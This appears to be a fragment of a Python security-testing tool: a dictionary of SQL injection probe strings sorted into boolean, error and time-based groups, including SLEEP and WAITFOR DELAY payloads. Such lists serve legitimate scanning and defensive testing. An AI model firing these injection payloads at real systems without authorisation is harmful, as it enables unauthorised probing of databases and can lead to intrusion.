SQLI_PAYLOADS = {
    "boolean": [
        "' OR 1=1--",
        "' OR 1=2--",
    ],
    "error": [
        "'",
        "\"",
        "' OR 'a'='a",
    ],
    "time": [
        "' OR SLEEP(5)--",
        "'; WAITFOR DELAY '0:0:5'--"
    ]
}
